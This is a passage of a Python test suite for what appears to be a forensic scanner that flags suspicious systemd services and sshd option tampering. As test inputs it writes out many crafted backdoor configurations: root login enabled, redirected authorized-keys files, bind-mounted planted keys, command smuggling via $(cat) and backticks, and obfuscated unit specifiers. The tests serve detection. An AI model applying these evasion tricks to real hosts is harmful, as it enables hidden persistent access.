    "home/a/.config/systemd/user/default.target.wants",
])
def test_a_service_that_is_only_wanted_is_checked(mine, host, directory, name):
    # systemd starts it up to version 239, which Amazon Linux 2 and Red Hat 8 have
    wanted = host / directory / name
    wanted.parent.mkdir(parents=True)
    (host / "data/x.service").write_text(SERVICE)
    wanted.symlink_to("/data/x.service")
    result, found = mine()
    assert (result.status, found) == ("success", {("suspicious-systemd-service", f"/{directory}/{name}")})
    wanted.unlink()
    os.mkfifo(wanted)
    assert mine()[0].status == "partial"
    wanted.unlink()
    wanted.symlink_to("/vol/x.service")
    assert mine()[0].status == "partial"
    # Otherwise, systemd takes the one in its own directory
    known = wanted.parent.parent / name
    known.write_text("[Service]\nExecStart=/usr/bin/true\n")
    assert mine()[0].status == "success"


@pytest.mark.parametrize("wanted, other", [
    ("etc/systemd/system/multi-user.target.wants", "etc/systemd/system"),
    ("home/a/.config/systemd/user/default.target.wants", "home/a/.config/systemd/user"),
    ("home/a/.config/systemd/user/default.target.wants", "home/b/.config/systemd/user"),
    ("etc/systemd/user/default.target.wants", "home/b/.config/systemd/user"),
])
def test_another_service_cannot_hide_one_that_is_only_wanted(mine, host, wanted, other):
    (host / wanted).mkdir(parents=True)
    (host / other).mkdir(parents=True, exist_ok=True)
    (host / "data/x.service").write_text(SERVICE)
    (host / wanted / "x.service").symlink_to("/data/x.service")
    if other.startswith("home/b"):
        (host / other / "x.service").write_text("[Service]\nExecStart=/usr/bin/true\n")
    else:  # systemd ignores this one
        (host / other / "x.service").symlink_to("gone.service")
    assert ("suspicious-systemd-service", f"/{wanted}/x.service") in mine()[1]


@pytest.mark.parametrize("directory", ["etc/systemd/system", "home/a/.config/systemd/user"])
def test_a_template_does_not_hide_a_service_that_is_only_wanted(mine, host, aws, directory):
    # systemd looks for the target of the link first
    wants = host / directory / "x.target.wants"
    wants.mkdir(parents=True)
    (host / directory / "x@.service").write_text("[Service]\nExecStart=/tmp/x %i\n")
    (host / "data/x").write_text(SERVICE)
    (wants / "x@1.service").symlink_to("../x@.service")
    template = ("suspicious-systemd-service", f"/{directory}/x@.service")
    assert mine()[1] == {template}
    (wants / "x@2.service").symlink_to("/data/x")
    assert mine()[1] == {template, ("suspicious-systemd-service", f"/{directory}/x.target.wants/x@2.service")}
    (wants / "x@3.service").symlink_to("/vol/x")
    mine()
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [f"/{directory}/x.target.wants/x@3.service"]


@pytest.mark.parametrize("wanted, other", [
    ("etc/systemd/system", "etc/systemd/system.control"),
    ("etc/systemd/system", "etc/systemd/system.attached"),
    ("home/a/.config/systemd/user", "home/a/.config/systemd/user.control"),
])
def test_a_directory_that_old_versions_of_systemd_ignore_does_not_hide_a_wanted_service(mine, host, wanted, other):
    (host / wanted / "x.target.wants").mkdir(parents=True)
    (host / other).mkdir(parents=True)
    (host / other / "x.service").write_text("[Service]\nExecStart=/usr/bin/true\n")
    (host / "data/x.service").write_text(SERVICE)
    (host / wanted / "x.target.wants/x.service").symlink_to("/data/x.service")
    assert mine()[1] == {("suspicious-systemd-service", f"/{wanted}/x.target.wants/x.service")}


@pytest.mark.parametrize("directory", ["etc/systemd/system", "home/a/.config/systemd/user"])
@pytest.mark.parametrize("target", ["/{}/app.service", "../app.service"])
def test_the_link_to_a_deleted_service_is_not_an_error(mine, host, aws, directory, target):
    # It is left if nobody disables the service first, and systemd ignores it
    wants = host / directory / "x.target.wants"
    wants.mkdir(parents=True)
    (wants / "app.service").symlink_to(target.format(directory))
    assert mine()[0].status == "success"
    (wants / "app2.service").symlink_to("/opt/app2.service")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [f"/{directory}/x.target.wants/app2.service"]


@pytest.mark.parametrize("before", [
    "Description=x \\\n\n",  # An empty line ends what a backslash continues
    "Description=x \\\r\n \t\r\n",
    "Description=x \\\n#\n;\n\n",
    "Description=x \\\\\n",  # Not a continuation: the first backslash belongs to the second
    "Description=x \\\n\0\n",
    "Description=x\0",
])
def test_the_lines_of_a_service_end_where_systemd_ends_them(mine, host, before):
    (host / "etc/systemd/system/x.service").write_bytes(f"[Service]\n{before}ExecStart=/tmp/x\n".encode())
    assert mine()[1] == {("suspicious-systemd-service", "/etc/systemd/system/x.service")}


@pytest.mark.parametrize("command", [
    "ExecStart=/bin/sh \\\n# comment \\\n  ; another\n /tmp/x\n",
    "ExecStart=/bin/sh \\\r\n /tmp/x",
    "ExecStart=/bin/sh \\\n\r /tmp/x\\",
    "ExecStart=/bin/sh" + " \\\n" * 300_000 + "/tmp/x",
], ids=["comments", "CRLF", "LFCR", "many"])
def test_a_command_of_a_service_can_have_several_lines(mine, host, command):
    (host / "etc/systemd/system/x.service").write_bytes(f"[Service]\n{command}".encode())
    started = time.monotonic()
    assert mine()[1] == {("suspicious-systemd-service", "/etc/systemd/system/x.service")}
    assert time.monotonic() - started < 5


def test_the_directories_of_user_services_can_be_one(mine, host):
    # So it is on every distribution
    for path in ("etc/systemd/user", "etc/xdg/systemd"):
        (host / path).mkdir(parents=True)
    (host / "etc/xdg/systemd/user").symlink_to("../../systemd/user")
    assert mine()[0].status == "success"


@pytest.mark.parametrize("directory", ["etc/systemd/user", "home/a/.config/systemd/user"])
def test_the_alias_of_a_removed_user_service_is_not_an_error(mine, host, directory):
    # Debian and Ubuntu packages leave it, for example if pipewire is removed
    units = host / "usr/lib/systemd/user"
    units.mkdir(parents=True)
    (units / "dbus.service").write_text("[Service]\nExecStart=/usr/bin/dbus-daemon\n")
    (host / directory).mkdir(parents=True)
    alias = host / directory / "pipewire-session-manager.service"
    alias.symlink_to("/usr/lib/systemd/user/wireplumber.service")
    assert mine()[0].status == "success"
    alias.unlink()
    alias.symlink_to("/opt/wireplumber.service")
    assert mine()[0].status == "partial"


@pytest.mark.parametrize("path", ["etc/systemd/system/x.service", "etc/cron.d/x", "etc/sudoers.d/x", "home/a/.ssh/x"])
def test_a_damaged_link_is_reported(mine, host, aws, monkeypatch, path):
    (host / "data/x").write_text("[Service]\nExecStart=/bin/true\n")
    (host / path).parent.mkdir(exist_ok=True)
    (host / path).symlink_to("/data/x")
    (host / "etc/systemd/system/other.service").write_text("[Service]\nExecStart=/bin/true\n")
    damage(monkeypatch, host / path)
    result, _ = mine()
    monkeypatch.undo()
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert (result.status, {e["path"] for e in artifacts["not_analyzed"]}) == ("partial", {f"/{path}"})


def test_the_alias_of_a_removed_service_is_not_an_error(mine, host, aws):
    # Debian and Ubuntu packages leave it, for example if chrony replaces systemd-timesyncd
    alias = host / "etc/systemd/system/dbus-org.freedesktop.timesync1.service"
    alias.symlink_to("/lib/systemd/system/systemd-timesyncd.service")
    units = host / "usr/lib/systemd/system"
    units.mkdir(parents=True)
    (host / "lib").symlink_to("usr/lib")
    assert mine()[0].status == "partial"  # The files of /usr may be on another volume
    (units / "chrony.service").write_text("[Service]\nExecStart=/usr/sbin/chronyd\n")
    assert mine()[0].status == "success"
    alias.unlink()
    alias.symlink_to("/opt/systemd-timesyncd.service")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/etc/systemd/system/dbus-org.freedesktop.timesync1.service"]


UNIT_OF_SSHD = "[Service]\nEnvironmentFile=-/etc/default/ssh\nExecStart=/usr/sbin/sshd -D $SSHD_OPTS\n"
KEYS = "AuthorizedKeysFile"


@pytest.mark.parametrize("path, text", [
    ("etc/default/ssh", f"# x\nSSHD_OPTS='-o {KEYS}=/vol/%u'\n"),
    ("etc/default/ssh", f"export SSHD_OPTS='-4 -o\"{KEYS} /vol/%u\"'\n"),
    ("etc/default/ssh", f"SSHD_OPTS=-u0 -o {KEYS}=/vol/%u\n"),  # systemd takes the whole line
    ("etc/sysconfig/ssh", f'SSHD_OPTS="-o{KEYS}=/vol/%u"\n'),
    ("etc/systemd/system/ssh.service", f"[Service]\nExecStart=-/usr/sbin/sshd -D -o {KEYS}=/vol/%%u\n"),
    ("etc/systemd/system/ssh.service.d/x.conf", f'[Service]\nExecStart=/usr/sbin/sshd -D -o "{KEYS} /vol/%%u"\n'),
    ("etc/systemd/system/ssh.service.d/x.conf", f'[Service]\nEnvironment="SSHD_OPTS=-o {KEYS}=/vol/%%u" X=y\n'),
    ("etc/systemd/system/service.d/x.conf", f'[Service]\nEnvironment="SSHD_OPTS=-o {KEYS}=/vol/%%u"\n'),
    ("etc/systemd/system.conf", f'[Manager]\nDefaultEnvironment="SSHD_OPTS=-o {KEYS}=/vol/%%u"\n'),
    ("etc/systemd/system.conf.d/x.conf", f'[Manager]\nDefaultEnvironment="SSHD_OPTS=-o {KEYS}=/vol/%%u"\n'),
    # On systems where /lib is not a link to /usr/lib
    ("lib/systemd/system.conf.d/x.conf", f'[Manager]\nDefaultEnvironment="SSHD_OPTS=-o {KEYS}=/vol/%%u"\n'),
    ("etc/systemd/system/x-y.service",
     f"[Service]\nEnvironment='A=-o {KEYS}=/vol/%%u'\nExecStart=/usr/sbin/sshd -D ${{A}}\n"),
])
def test_other_options_of_sshd_are_reported(mine, host, aws, path, text):
    (host / "etc/systemd/system/ssh.service").write_text(UNIT_OF_SSHD)
    (host / path).parent.mkdir(parents=True, exist_ok=True)
    (host / path).write_text(text)
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [f"/{path}"]


@pytest.mark.parametrize("options", [
    "-f /data/sshd", "-D -f/data/sshd", "-p 22 -u0 -h /x -f /data/sshd $X", "-D -o PermitRootLogin=yes", "-D $A",
])
def test_a_service_that_starts_sshd_with_other_options_is_reported(mine, host, aws, options):
    (host / "etc/systemd/system/ssh.service").write_text(f"[Service]\nExecStart=/usr/sbin/sshd {options}\n")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/etc/systemd/system/ssh.service"]


def test_other_environment_files_of_sshd_are_examined(mine, host, aws):
    (host / "etc/systemd/system/sshd.service").write_text(
        "[Service]\nEnvironmentFile=-/data/options\nEnvironmentFile=-/data/gone\nExecStart=/usr/sbin/sshd $OPTIONS\n"
    )
    (host / "data/options").write_text("OPTIONS=-u0\n")
    assert mine()[0].status == "success"
    (host / "data/options").write_text("OPTIONS=-oPermitRootLogin=yes\n")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/data/options"]


IN_UNIT = "etc/systemd/system/ssh.service"
IN_DROP_IN = "etc/systemd/system/ssh.service.d/x.conf"


@pytest.mark.parametrize("path, text", [
    ("etc/default/ssh", 'SSHD_OPTS="-4 \\\n-f /data/sshd"'),
    ("etc/default/ssh", "SSHD_OPTS=-o\\ PermitRootLogin=yes"),
    ("etc/default/ssh", "SSHD_OPTS=\"'-f' /data/sshd\""),
    ("etc/default/ssh", "SSHD_OPTS=-4#x -f/data/sshd"),
    ("etc/sysconfig/sshd", f"OPTIONS=-Do{KEYS}=/vol/%u"),
    # An init script reads these files with a shell
    ("etc/default/ssh", "X=1; SSHD_OPTS=-f/data/sshd"),
    ("etc/default/ssh", "X=1 SSHD_OPTS=-f/data/sshd"),
    ("etc/default/ssh", "SSHD_OPTS=4 OPTIONS=-f/data/sshd"),
    ("etc/default/ssh", 'SSHD_OPTS="$(cat /data/options)"'),
    ("etc/default/ssh", "SSHD_OPTS=`cat</data/options`"),
    ("etc/default/ssh", "X=1&&. /data/options"),
    ("etc/default/ssh", ". /data/options"),
    ("etc/default/ssh", "A='/usr/sbin/sshd -f /data/x'"),  # Another service can use it
    ("etc/default/ssh", "SSHD_OPTS=-f /data/program"),  # Runs this program
    ("etc/default/ssh", 'SSHD_OPTS="\0-f /data/sshd"'),  # dash ignores this character
    (IN_UNIT, "[Service]\nExecStart=/usr/sbin/sshd -\\x66 /data/sshd"),
    (IN_UNIT, "[Service]\nExecStart=/usr/sbin/ss\\x68d -f /data/sshd"),
    (IN_UNIT, "[Service]\nExecStart=/usr/sbin/ss'h'd -f /data/sshd"),
    (IN_UNIT, "[Service]\nExecStart=@/usr/sbin/sshd sshd -f /data/sshd"),
    (IN_UNIT, "[Service]\nExecStart=/usr/sbin/sshd -Df/data/sshd"),
    (IN_UNIT, "[Service]\nExecStart=/usr/sbin/sshd -k -o -f /data/sshd"),  # "-o" is the value of -k
    (IN_UNIT, "[Service]\nExecStart=/usr/sbin/sshd -D $A$SSHD_OPTS"),
    (IN_UNIT, "[Service]\nExecStart=/usr/sbin/sshd -D -f /data/%i"),
    (IN_UNIT, "[Service]\nExecStart=/usr/sbin/sshd -D -o Include=/data/sshd"),
    (IN_UNIT, "[Service]\nExecStart=/bin/true ; /usr/sbin/sshd -f /data/sshd"),
    (IN_UNIT, "[Service]\nExecStart=/bin/sh -c 'exec /usr/sbin/sshd -f /data/sshd'"),
    (IN_UNIT, "[Service]\nExecStart=/bin/sh -c 'exec /usr/sbin/sshd `cat /data/options`'"),
    (IN_UNIT, "[Service]\nExecStart=/usr/bin/xargs -a /data/options /usr/sbin/sshd"),
    (IN_UNIT, "[Service]\nExecStart=/usr/bin/env A=1 /usr/sbin/sshd"),
    (IN_UNIT, "[Service]\nExecStart=/usr/bin/test 1 ; /usr/bin/xargs -a /data/options /usr/sbin/sshd"),
    (IN_DROP_IN, "[Service]\nEnvironment=X=PermitRootLogin=yes\nExecStart=/usr/sbin/sshd -o $X"),
    (IN_DROP_IN, '[Service]\nEnvironment="SSHD_OPTS=\\x2df /data/sshd"'),
    # systemd replaces %p and %N by the name of the service
    ("etc/systemd/system/sshd.service", "[Service]\nExecStart=/usr/sbin/%p -D -f /data/evil"),
    ("etc/systemd/system/sshd.service", '[Service]\nExecStart=-"/usr/sbin/\\x25N" -D -f /data/evil'),
    (IN_UNIT, "[Service]\nExecStart=/usr/sbin/%pd -D -f /data/evil"),
    ("etc/systemd/system/SSHD_OPTS.service.d/x.conf", "[Service]\nExecStart=/usr/sbin/%i"),
    (IN_DROP_IN, '[Service]\nEnvironment="%p=-f /data/sshd"\nExecStart=/usr/sbin/sshd $ssh'),
    (IN_DROP_IN, "[Service]\nEnvironment=X=1 A%p=-f/data/sshd\nExecStart=/usr/sbin/sshd $Assh"),
    ("etc/systemd/system/sshd.service", "[Service]\nExecStart=/usr/bin/env /usr/sbin/%p -D -f /data/evil"),
    ("etc/systemd/system/sshd.service", "[Service]\nExecStart=/bin/sh -c 'exec /usr/sbin/%N -D -f /data/evil'"),
    ("etc/systemd/system/sshd.service", "[Service]\nExecStart=/usr/bin/env %p -r -f /data/evil"),
    ("etc/systemd/system/sshd@.service", "[Service]\nExecStart=/usr/bin/env %p -r -f /data/evil"),
    ("etc/systemd/system/x-sshd.service", "[Service]\nExecStart=/usr/bin/env %j -r -f /data/evil"),
    ("etc/systemd/system/x@.service", "[Service]\nExecStart=/usr/bin/env /usr/sbin/s%id -f /data/evil"),
    ("etc/systemd/system/x@.service", "[Service]\nExecStart=/usr/sbin/%i -f /data/evil"),
    ("etc/systemd/system/x@.service", "[Service]\nExecStart=/usr/%I -f /data/evil"),
    ("etc/systemd/system/x@.service", "[Service]\nExecStart=/usr/bin/env s%i -f /data/evil"),
    ("etc/systemd/system/x@shd.service", "[Service]\nExecStart=/usr/bin/env s%i -f /data/evil"),
    ("etc/systemd/system/x@usr-sbin-sshd.service", "[Service]\nExecStart=/usr/bin/env /%I -f /data/evil"),
    ("etc/systemd/system/ss.service", "[Service]\nExecStart=/usr/bin/env %phd -f /data/evil"),
    ("etc/systemd/system/hd.service", "[Service]\nExecStart=/bin/sh -c 'exec ss%p -f /data/evil'"),
    ("etc/systemd/system/x.service", "[Service]\nExecStart=/bin/sh -c 'a=x%%sshd; exec /usr/sbin/$${a#x%%} -f /data/evil'"),
    ("etc/systemd/system/x.service", "[Service]\nExecStart=/usr/sbin/logger/sshd -f /data/evil"),
    ("etc/systemd/system/x@sshd.service", "[Service]\nExecStart=/usr/bin/env %i -r -f /data/evil"),
    ("etc/systemd/system/x.service.d/x.conf", "[Service]\nExecStart=/usr/sbin/%p -f /data/evil"),  # x can be an alias
    # The name of the instance can be an option
    ("etc/systemd/system/x@.service", "[Service]\nEnvironment=A=%I\nExecStart=/usr/sbin/sshd -D $A"),
    (IN_DROP_IN, "[Service]\nEnvironment=SSHD_OPTS=-f D=/data/sshd\nExecStart=/usr/sbin/sshd $SSHD_OPTS $D"),
])
def test_unusual_options_of_sshd_are_reported(mine, host, aws, path, text):
    # systemd, the shell and sshd each have their own rules for quotes, escapes and options
    (host / IN_UNIT).write_text(UNIT_OF_SSHD)
    (host / path).parent.mkdir(parents=True, exist_ok=True)
    (host / path).write_text(text + "\n")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [f"/{path}"]


@pytest.mark.parametrize("path, text", [
    (IN_UNIT, "[Service]\nExecStart=/usr/sbin/sshd -D -f /data/ok -o PermitRootLogin=yes\n"),
    ("etc/default/ssh", "SSHD_OPTS='-f /data/ok -o PermitRootLogin=yes'\n"),
])
def test_the_configuration_cannot_hide_the_options_of_sshd(mine, host, aws, path, text):
    # With -f, sshd does not read the first file, so it may include anything
    for file, content in ((IN_UNIT, UNIT_OF_SSHD), ("etc/ssh/sshd_config", f"Include /{path}\n"),
                          ("data/ok", "PermitRootLogin no\n"), (path, text)):
        (host / file).parent.mkdir(exist_ok=True)
        (host / file).write_text(content)
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert f"/{path}" in [e["path"] for e in artifacts["not_analyzed"]]


@pytest.mark.parametrize("name", ["y.service.d", "y@.service.d", "y@1.service.d", "y-.service.d", "z.service.d"])
def test_every_name_of_a_service_that_starts_sshd_counts(mine, host, aws, name):
    unit = {"y-.service.d": "y-a.service"}.get(name, "y@1.service" if "@" in name else "y.service")
    (host / "etc/systemd/system" / unit).write_text("[Service]\nExecStart=/usr/sbin/sshd -D $OPTIONS\n")
    (host / "etc/systemd/system/z.service").symlink_to(unit)
    (host / "etc/systemd/system" / name).mkdir()
    (host / "etc/systemd/system" / name / "a.conf").write_text("[Service]\nEnvironment=OPTIONS=-oPermitRootLogin=yes\n")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [f"/etc/systemd/system/{name}/a.conf"]


@pytest.mark.parametrize("target", ["sshd.service", "/etc/systemd/system/sshd.service", "/usr/lib/systemd/system/sshd.service"])
def test_an_alias_counts_wherever_its_link_leads(mine, host, aws, target):
    # systemd only takes the name of the target
    units = host / "usr/lib/systemd/system"
    units.mkdir(parents=True)
    (units / "sshd.service").write_text("[Service]\nExecStart=/usr/sbin/sshd -D $OPTIONS\n")
    directory = host / "etc/systemd/system"
    (directory / "x.service").write_text("[Service]\nExecStart=/usr/bin/x\n")
    (directory / "a.service").symlink_to(target)
    (directory / "b.service").symlink_to("a.service")
    (directory / "b.service.d").mkdir()
    (directory / "b.service.d/x.conf").write_text("[Service]\nEnvironment=OPTIONS=-oPermitRootLogin=yes\n")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/etc/systemd/system/b.service.d/x.conf"]


def test_very_many_options_of_sshd_are_reported_once(mine, host, aws):
    line = "ExecStart=/usr/sbin/sshd" + " -f/a" * 20_000 + "\n"
    names = "ExecStart=/usr/sbin/sshd " + " ".join(f"-f /{n}" for n in range(20_000)) + "\n"
    (host / IN_UNIT).write_text("[Service]\n" + line * 10 + names)
    for n in range(3):
        (host / f"etc/systemd/system/x{n}.service").symlink_to("ssh.service")
    started = time.monotonic()
    assert mine()[0].status == "partial"
    assert time.monotonic() - started < 10
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert len(artifacts["not_analyzed"]) <= 5


@pytest.mark.parametrize("path, text", [
    ("etc/default/ssh", "SSHD_OPTS=" + " " * MB + '"'),
    ("etc/default/ssh", " " * MB + "SSHD_OPTS" + " " * MB + '"='),
    (IN_UNIT, "[Service]\nEnvironment='" + "x" * MB),
    (IN_UNIT, "[Service]\nEnvironment=OPTIONS=" + " " * MB + '"'),
    ("etc/systemd/system.conf", "[Manager]\nDefaultEnvironment=OPTIONS=" + " " * MB + '"'),
    (IN_UNIT, "[Service]\nExecStart=" + "%p" * MB + "."),
    (IN_UNIT, "[Service]\nExecStart=/usr/sbin/sshd -o" + " " * MB + '"' + "a" * MB),
    (IN_UNIT, "[Service]\nExecStart=/" + "a/" * MB + "sshd"),
    (IN_UNIT, "[Service]\nExecStart=" + "\\U0" * MB + "sshd"),
    (IN_UNIT, "[Service]\nExecStart=" + "/usr/bin/test sshd " * 100_000 + ";"),
])
def test_crafted_blanks_and_words_do_not_take_long(mine, host, path, text):
    (host / IN_UNIT).write_text(UNIT_OF_SSHD)
    (host / path).parent.mkdir(parents=True, exist_ok=True)
    (host / path).write_text(text)
    started = time.monotonic()
    mine()
    assert time.monotonic() - started < 10


@pytest.mark.parametrize("path, text", [
    ("etc/default/ssh", "SSHD_OPTS={}"),
    ("etc/systemd/system/ssh.service", "[Service]\nExecStart=/usr/sbin/sshd {}"),
    ("etc/systemd/system/ssh.service", "[Service]\nEnvironment=SSHD_OPTS={}"),
])
def test_long_options_of_sshd_do_not_stall_the_analysis(mine, host, path, text):
    (host / path).parent.mkdir(exist_ok=True)
    (host / path).write_text(text.format("-x" * MB))
    started = time.monotonic()
    assert mine()[0].status == "partial"
    assert time.monotonic() - started < 10


@pytest.mark.parametrize("path", ["/vol/options", "/data/*.conf", "/run/options"])
def test_an_environment_file_of_sshd_that_cannot_be_read_is_reported(mine, host, aws, path):
    (host / "etc/systemd/system/sshd.service").write_text(f"[Service]\nEnvironmentFile=-{path}\n")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [path]


def test_the_ordinary_options_of_sshd_are_not_an_error(mine, host):
    instance_connect = "/usr/share/ec2-instance-connect/eic_run_authorized_keys"
    for path, text in {
        "etc/systemd/system/ssh.service": UNIT_OF_SSHD,
        "etc/systemd/system/sshd@.service": "[Service]\nExecStart=-/usr/sbin/sshd -i $OPTIONS $CRYPTO_POLICY\n",
        "etc/systemd/system/sshd-keygen@.service": "[Service]\nExecStart=/usr/libexec/openssh/sshd-keygen %i -f x\n",
        "usr/lib/systemd/system/ssh.service.d/ec2-instance-connect.conf": "[Service]\nExecStart=\n"
        f'ExecStart=/usr/sbin/sshd -D -o "AuthorizedKeysCommand {instance_connect} %%u %%f" '
        '-o "AuthorizedKeysCommandUser ec2-instance-connect" $SSHD_OPTS\n',
        "etc/default/ssh": "# Options to pass to sshd\nSSHD_OPTS=\n",
        "etc/sysconfig/sshd": "# don't\n; don't\nOPTIONS=\"-u0 -f /etc/ssh/sshd_config\"\n"
        "CRYPTO_POLICY='-oCiphers=aes256-gcm@openssh.com,aes256-ctr -oMACs=hmac-sha2-256'\nLANG=\"C\"\n",
        "usr/lib/systemd/system/sshd.service": "[Service]\nEnvironmentFile=-/etc/sysconfig/sshd\n"
        "EnvironmentFile=-/etc/crypto-policies/back-ends/opensshserver.config\n"
        "ExecStart=/usr/sbin/sshd -D $OPTIONS $CRYPTO_POLICY\n",
        "etc/crypto-policies/back-ends/opensshserver.config": "Ciphers aes256-ctr\nGSSAPIKeyExchange no\n",
        "etc/systemd/system/x.service": "[Service]\n# was: ExecStart=/usr/sbin/sshd -D -f /etc/ssh/old\n"
        "  ;EnvironmentFile=/run/x\nExecStart=/usr/sbin/sshd -t\nExecStop=/usr/bin/pkill -x sshd\n"
        "ExecStartPre=-/bin/mkdir -p /run/sshd\nExecStartPre=+/usr/bin/install -d -m 0755 /run/sshd\n"
        "ExecStartPost=/usr/bin/systemctl --no-block try-restart sshd.service\n",
        "etc/systemd/system/java.service": "[Service]\nEnvironment=OPTIONS=-Xmx1g\nEnvironmentFile=/vol/x\n",
        "etc/systemd/system.conf": "[Manager]\n#DefaultEnvironment=\nDefaultEnvironment=JAVA_OPTS=-Xmx1g\n",
        "etc/ssh/sshd_config": "PermitRootLogin no\n",
    }.items():
        (host / path).parent.mkdir(parents=True, exist_ok=True)
        (host / path).write_text(text)
    result, found = mine()
    assert (result.status, found) == ("success", set())


def test_the_options_of_sshd_with_an_open_quote_are_reported(mine, host):
    (host / "etc/default").mkdir()
    (host / "etc/default/ssh").write_text("SSHD_OPTS='-o AuthorizedKeysFile=/vol/%u\n'\nX='\n")
    assert mine()[0].status == "partial"


@pytest.mark.parametrize("name", ["x.service", "docker.service.d/override.conf"])
@pytest.mark.parametrize("command", [" ", "\t", "\f", "'", '"/usr/bin/x', "'/usr/bin/x -a", '/usr/bin/x"', "\\"])
def test_a_command_that_is_blank_or_not_complete_does_not_cost_a_finding(mine, host, command, name):
    # An administrator can leave a blank after "ExecStart=", which removes the command of a package
    (host / "etc/crontab").write_text(CRON)
    (host / "etc/systemd/system/a.service").write_text(SERVICE)
    (host / "etc/rc.local").write_text("#!/bin/sh\n/data/implant\n")
    path = host / "etc/systemd/system" / name
    path.parent.mkdir(exist_ok=True)
    path.write_text(f"[Service]\nExecStart={command}\n\nExecStart=/usr/bin/dockerd -H fd://\n")
    result, found = mine()
    assert (result.status, len(found)) == ("success", 3)


@pytest.mark.parametrize("name, command", [
    ("vpnc@.service", "-/etc/vpnc/scripts.d/%i-preup.sh"),
    ("balboa-backend@.service", "/usr/bin/balboa-%i"),
    ("c.service", "/usr/local/bin/%N.sh"),
    ("c@.service", "/opt/%i/run %i /srv/%i"),
    ("getty@.service", "-/sbin/agetty -o '-p -- \\\\u' --noclear %I $TERM"),
    ("sshd-keygen@.service", "/usr/libexec/openssh/sshd-keygen %i"),
])
def test_a_program_that_cannot_be_sshd_is_not_an_error(mine, host, name, command):
    (host / "etc/systemd/system" / name).write_text(f"[Service]\nExecStart={command}\n")
    result, found = mine()
    assert (result.status, found) == ("success", set())


def test_directories_that_systemd_names_in_a_program_are_known(mine, host):
    unit = host / "etc/systemd/system/x.service"
    unit.write_text("[Service]\nExecStart=%h/bin/x%%p\nEnvironment=X=%n\n")  # Common in services of users
    result, found = mine()
    assert (result.status, found) == ("success", set())
    for directory in ("%T", "%V"):
        unit.write_text(f"[Service]\nExecStart={directory}/implant\n")
        assert mine()[1] == {("suspicious-systemd-service", "/etc/systemd/system/x.service")}


@pytest.mark.parametrize("path, text", [
    # systemd 219 of Amazon Linux 2 reads the other file
    ("etc/systemd/system/x.service", ".include /data/unit"),
    # sshd then finds other files, such as another sshd_config
    (IN_DROP_IN, "[Service]\nBindReadOnlyPaths=/data/sshd:/etc/ssh/sshd_config"),
    (IN_DROP_IN, "[Service]\nBindPaths = /data/keys:/root/.ssh/authorized_keys"),
    (IN_DROP_IN, "[Service]\nRootDirectory=/data"),
    (IN_UNIT, "[Service]\nRootImage=/data/image\nExecStart=/usr/sbin/sshd"),
    ("etc/systemd/system/service.d/x.conf", "[Service]\nTemporaryFileSystem=/etc/ssh"),
    (IN_DROP_IN, "[Service]\nPassEnvironment=SSHD_OPTS"),
])
def test_a_service_that_uses_other_files_is_reported(mine, host, aws, path, text):
    (host / IN_UNIT).write_text(UNIT_OF_SSHD)
    (host / path).parent.mkdir(exist_ok=True)
    (host / path).write_text(text + "\n")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [f"/{path}"]


KEYS_OF_HOST = "${CREDENTIALS_DIRECTORY}/ssh.ephemeral-authorized_keys-all .ssh/authorized_keys"
UNIT_OF_OPENSSH_10 = (  # Of Ubuntu 26.04, Fedora 43 and openSUSE Tumbleweed
    f'[Service]\nEnvironmentFile=-/etc/default/ssh\nExecStart=-/usr/sbin/sshd -i $SSHD_OPTS -o "{KEYS} {KEYS_OF_HOST}"\n'
    "StandardInput=socket\nImportCredential=ssh.ephemeral-authorized_keys-all\n"
)
IN_UNIT_OF_OPENSSH_10 = "usr/lib/systemd/system/sshd@.service"


def test_the_service_of_openssh_10_is_not_an_error(mine, host):
    (host / IN_UNIT_OF_OPENSSH_10).parent.mkdir(parents=True)
    (host / IN_UNIT_OF_OPENSSH_10).write_text(UNIT_OF_OPENSSH_10)
    (host / "etc/credstore").mkdir()
    (host / "etc/credstore/tls.key").touch()
    result, found = mine()
    assert (result.status, found) == ("success", set())


@pytest.mark.parametrize("path, text", [
    # Whoever has one of these keys can log in
    ("etc/credstore/ssh.ephemeral-authorized_keys-all", "ssh-ed25519 AAAA"),
    ("etc/credstore.encrypted/ssh.ephemeral-authorized_keys-all", "x"),
    ("usr/lib/credstore/ssh.authorized_keys.root", "ssh-ed25519 AAAA"),
    ("usr/local/lib/credstore/ssh.ephemeral-authorized_keys-all", "ssh-ed25519 AAAA"),
